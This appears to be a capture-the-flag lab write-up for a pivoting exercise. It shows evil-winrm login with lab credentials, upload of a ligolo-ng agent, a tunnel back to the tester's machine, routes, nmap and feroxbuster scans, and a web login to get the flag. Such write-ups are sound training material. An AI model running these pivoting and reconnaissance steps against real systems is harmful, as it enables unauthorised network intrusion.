# Pivot smarter (HSM)


Two labs often a group lab 

<img width="384" height="286" alt="image" src="https://github.com/user-attachments/assets/7b683605-04a3-488c-9966-9a3c363bdb8b" />


## Objective

You're a penetration tester on the Hack Smarter Red Team. During the engagement, you have discovered credentials for a web server but your attack machine does NOT have direct access to port 80 on the web server.

## Your goal:

	Connect to the Windows Server.
	Use the Windows Server as a pivot point to access the web server.
	Discover the login for the web server.
	Log in to demonstrate impact (and retrieve the flag).


```bash 
Windows Server = Credentials
j.smith
HackSmarter123
```

```bash
Web Server - Credentials
t.ramsbey
HackSmarter123321123
```


## 1. Connect to the Windows Server.

Tried multiple times with xfreerdp but failed so switched to Evil-winrm

<img width="1477" height="570" alt="image" src="https://github.com/user-attachments/assets/334237b0-5ba8-4098-aae4-d85fbbdd4b8f" />


```bash 
evil-winrm evil-winrm -u 'j.smith' -p 'HackSmarter123' -i 10.1.28.177 
```

<img width="1158" height="390" alt="image" src="https://github.com/user-attachments/assets/78fb078a-bb08-4b85-8ca1-cac8f4334be6" />


Check privileges 

<img width="799" height="188" alt="image" src="https://github.com/user-attachments/assets/a3c36373-dc0c-4d45-a894-a13425e3a01f" />


uploading the ligolo-ng agent to the target 

<img width="1481" height="515" alt="image" src="https://github.com/user-attachments/assets/c96f08c6-b138-4544-9872-9ab44711fe51" />


Extracting the zip file 

<img width="837" height="515" alt="image" src="https://github.com/user-attachments/assets/ab632d06-6232-4afa-adda-33a9afb4ac76" />


## Use the Windows Server as a pivot point to access the web server.

Setting-up ligolo proxy 

<img width="1327" height="490" alt="image" src="https://github.com/user-attachments/assets/0b2f9e81-9465-4991-acb7-c308db4549cb" />


connection established to ligolo

```bash 
.\agent.exe -connect 10.200.145.12:11601 -ignore-cert
```

<img width="1479" height="498" alt="image" src="https://github.com/user-attachments/assets/9c036b79-6dfc-4619-8efd-d7607f2b0b74" />


selecting the current session and observing the route-list 

<img width="1017" height="489" alt="image" src="https://github.com/user-attachments/assets/62b0ba7c-a4c0-436f-b93c-ba04e71e6ec9" />


Creating a interface called pivot 

<img width="1087" height="834" alt="image" src="https://github.com/user-attachments/assets/a322d546-77ab-42ec-a496-393634c809ee" />


Adding the route name 

```bash
route_add --name pivot --route 240.0.0.1/32
```



```bash
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » route_add --name pivot --route 240.0.0.1/32 
INFO[1027] Route created. 
```


Starting the tunnel using our created (pivot) interface 

```bash
tunnel_start --tun pivot
```


```bash
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » tunnel_start --tun pivot
INFO[1093] Starting tunnel to EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR (0effc9606665)
```


now we are creating a route from our pivot tunnel to the target machine ( web server)

```bash
route_add --name pivot --route 10.1.94.227/32
```

```bash
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » route_add --name pivot --route 10.1.94.227/32
INFO[2150] Route created.
```

## Discover the login for the web server.

Using nmap to check the ports of the target web 

```bash
nmap -sC -A 10.1.94.227 
```

<img width="1062" height="549" alt="image" src="https://github.com/user-attachments/assets/f57c7a4d-d9c8-4aeb-a567-67021962f819" />


web interface 

<img width="1076" height="996" alt="image" src="https://github.com/user-attachments/assets/950e14fb-447a-4ce2-8610-87745484ab73" />


using feroxbuster to find out all directories

```bash
feroxbuster -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u "http://10.1.94.227/" -x html
```

<img width="1371" height="646" alt="image" src="https://github.com/user-attachments/assets/10ff345c-d0df-4172-9d08-07712226531a" />


Accessing the login page from the credentials 

```bash
Web Server - Credentials
t.ramsbey
HackSmarter123321123
```

<img width="752" height="361" alt="image" src="https://github.com/user-attachments/assets/3a96a985-936b-4f74-a10c-667cee71315e" />


## Log in to demonstrate impact (and retrieve the flag).

 The flag 

<img width="921" height="272" alt="image" src="https://github.com/user-attachments/assets/3ff08648-5aaf-4b73-b309-b883d89c29ef" />


DONE 
